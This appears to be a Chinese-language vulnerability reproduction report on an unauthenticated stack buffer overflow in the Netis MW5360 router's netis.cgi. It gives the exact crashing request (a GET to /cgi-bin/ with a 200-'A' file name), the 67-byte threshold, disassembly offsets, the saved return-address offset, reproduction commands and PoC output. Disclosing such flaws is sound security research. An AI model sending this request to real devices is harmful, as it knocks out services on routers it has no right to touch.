# VULN-mw5360-21-stkof-argv0-main —— Netis MW5360 V1.0.1.7563 未认证 argv[0] 长路径名栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi` 的 `main`（0x407218）
- 类型：CWE-121 栈缓冲区溢出（未限长 `strncpy`，数据来自 boa 构造的 argv[0]）
- 触发：未认证 `GET /cgi-bin/<204 字节组件>.cgi`（200 个 `A` + `.cgi`）
- 可观察现象（对照 → 触发）：
  - 对照：`/cgi-bin/zzz.cgi` 与 54 字节组件（50 个 `A` + `.cgi`）均返回 HTTP 200 空响应，`/var/log/boa.log` 无新增 `segv_handler` 行
  - 触发：204 字节组件返回 HTTP 200 空响应，`/var/log/boa.log` 新增一行
    `./AAAA…AAAA.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 SIGSEGV handler 的记录）；
    崩溃后 `GET /login.html` 仍为 200（只有该次 CGI 子进程死亡，boa 存活）
  - 全程未带 Cookie，`skk_get.cgi` routerState 返回 `"login_flag":"0"`；溢出发生在 `check_login()`（0x40759c 调用）之前
- 证据（本目录）：
  - `evidence/VULN-mw5360-21-stkof-argv0-main.pcap` —— 74 帧真实抓包，sha256 `4867b09bbcea265be6032fc444f21cc83594742edad42c8c4e3e04892f57f589`，
    nonce `RV-bcfa341154d6cb897184782a`（PCAP 里 5 个请求都带 `X-Repro-Nonce`）
  - `poc/vuln-mw5360-21-stkof-argv0-main.py` —— 可独立运行，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
  `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5 High**
  （按本批同类溢出条目的口径只计「稳定崩溃」的 A:H；覆盖 `$ra` 之后能否控制执行流未验证，见 §7）

## 2. 前置条件与边界

- 无需认证：全程无 Cookie，`login_flag=0`；溢出位于 main 的 argv[0] 路径分量解析循环，在 `check_login()` 之前执行。
- 无需非默认配置：出厂 MIB 即可。
- 触发条件：URL path 的最后一个路径分量长度 ≥ 67 字节（`./` 之后的 argv[0] 分量；单调阈值实测 66 字节分量不崩、67 字节分量崩；本 PoC 用 200 个 `A` + `.cgi` = 204 字节）。
- 只影响该次请求的 CGI 子进程：boa 仍正常服务（`GET /login.html` → 200）。
- 边界：未验证真实设备上是否同样、以及该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像名里的命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，
  实际执行未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_m21b <镜像名>`，`docker port mw5360_m21b 80/tcp` → 宿主端口 56290
- 容器内观测（lab 特有）：PoC 用 `docker exec <容器> /hostbin/busybox sh -c "cat /var/log/boa.log"` 读 `segv_handler` 行

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
docker run -itdP --name mw5360_m21c 固件镜像
PORT=$(docker port mw5360_m21c 80/tcp | sed 's/.*://')
# 等 HTTP 就绪（curl / -> 200）
python3 poc/vuln-mw5360-21-stkof-argv0-main.py --target http://127.0.0.1:$PORT
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-21-stkof-argv0-main.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-21-stkof-argv0-main \
    --iface lo0 --capture-port $PORT --max-secs 30 --json
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-21-stkof-argv0-main.pcap`，74 帧，32.0 KB
- sha256：`4867b09bbcea265be6032fc444f21cc83594742edad42c8c4e3e04892f57f589`
- 本次运行 nonce：`RV-bcfa341154d6cb897184782a`（PCAP 中 5 个请求均带 `X-Repro-Nonce` 头）
- 逐流摘要（`tshark -r ... -d tcp.port==56290,http -Y http.request`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`（未登录态对照）
  - frame 31: `GET /cgi-bin/zzz.cgi`（短名对照）
  - frame 43: `GET /cgi-bin/AAA…(50 个 A)…AAA.cgi`（54 字节分量对照）
  - frame 55: `GET /cgi-bin/AAA…(200 个 A)…AAAA.cgi`（204 字节分量触发）
  - frame 67: `GET /login.html`（崩溃后 boa 仍存活）
  - 响应帧 23/34/46/58/69 的 `http.response.code` 均为 200

### 5.2 关键响应 / 日志

PoC 输出（抓包 run）：

```
[PASS] baseline: no segv_handler line in boa.log: segv_count=0
[PASS] unauthenticated context: routerState reports login_flag=0: HTTP 200 login_flag=0
[PASS] control: /cgi-bin/zzz.cgi -> HTTP 200, no crash: HTTP 200 len=0 segv_count=0
[PASS] control: 54-byte component (50A+.cgi, fits 64-byte buffer) -> no crash: HTTP 200 len=0 segv_count=0
[PASS] trigger: 204-byte argv[0] component answers HTTP 200: HTTP 200 len=0
[PASS] trigger: boa.log gained a segv_handler line naming the long CGI path: new=['./AAAA…AAAA.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] service alive after crash: GET /login.html -> 200: HTTP 200
REPRO_VERDICT: PASS unauthenticated GET /cgi-bin/AAAAAAAAAAAA...AAAA.cgi (204-byte argv[0] component) -> HTTP 200 and boa.log gained ...
```

静态依据（`/bin/netis.cgi.mips` 基址 0x400000，线性反汇编，符号来自 .dynsym）：

- boa（vendor Boa/0.94.14rc21，0x4041d8 起）对 `/cgi-bin/*.cgi` 构造 `argv[0] = "./" + basename`：
  `strrchr(path,'/')` 后在 `/` 处 `sb $zero` 截断并取 basename，再 malloc(len+3) 写入 `"./"`+basename；
- `main`（0x407218）在 `check_login()`（0x40759c 调用）之前解析 argv[0]：
  - 0x40733c `memset($fp+0x148, 0, 0x40)` —— 0x40 字节栈缓冲区
  - 0x407374 `index_next_char(argv[0], '/', &$fp+0x188)` —— 找下一个 `/`（或串尾）
  - 0x4073a8 `strncpy($fp+0x148, argv[0]+start, idx-start)` —— 长度 = 分量长度，无上界判断
  - 0x4073b0 `idx = *(int*)($fp+0x188) + 1` —— 此时 `$fp+0x188` 的 int idx 已被越界拷贝覆盖
    （分量长度 ≥ 0x43 时字节落入 $fp+0x188 起 4 字节）
  - 下一轮用被改写的 idx 去 `lb argv[0][idx]` → 越界读 → SIGSEGV
- 触发后日志里的 `segv_handler+0x40` 是二进制自带 SIGSEGV 处理（`backtrace_symbols_fd` 输出）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv_handler 行 | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | login_flag=0 | login_flag=0 |
| 对照（短名） | `GET /cgi-bin/zzz.cgi` | 200、无崩溃 | HTTP 200，segv_count=0 |
| 对照（54 字节） | `GET /cgi-bin/<50A>.cgi` | 200、无崩溃（≤64 字节缓冲） | HTTP 200，segv_count=0 |
| 触发（204 字节） | `GET /cgi-bin/<200A>.cgi` | 200 且 boa.log 新增 segv_handler 行 | HTTP 200；新增 `./AAA…cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后服务 | `GET /login.html` | 200（boa 存活） | HTTP 200 |

## 7. 没测 / 未成功的部分（如实边界）

- 未构造可控返回地址的完整利用：栈帧 0x1c8 字节，保存的 `$ra` 在 `$fp+0x1c4`（距缓冲区 0x7c 字节）；
  本 PoC 只用 204 字节使 idx 覆盖并崩溃，未验证 RCE。按同类条目口径只按 A:H 记 7.5。
- 未验证真实设备上的行为（处理路径同为 boa + netis.cgi，预期一致）。
- 未在「崩溃遗留 apmib 锁」这一点上做验证（本路径不落 `/tmp/lock_all.lock`；实测崩溃后 skk_get 仍 200）。
- 只在 lab 容器（qemu-mipsel 用户态）观察崩溃；未反汇编比对 qemu 的栈布局差异。

## 8. 参考

- 本批同类栈溢出条目：VULN-mw5360-06 / VULN-mw5360-07 / VULN-mw5360-08 / VULN-mw5360-09
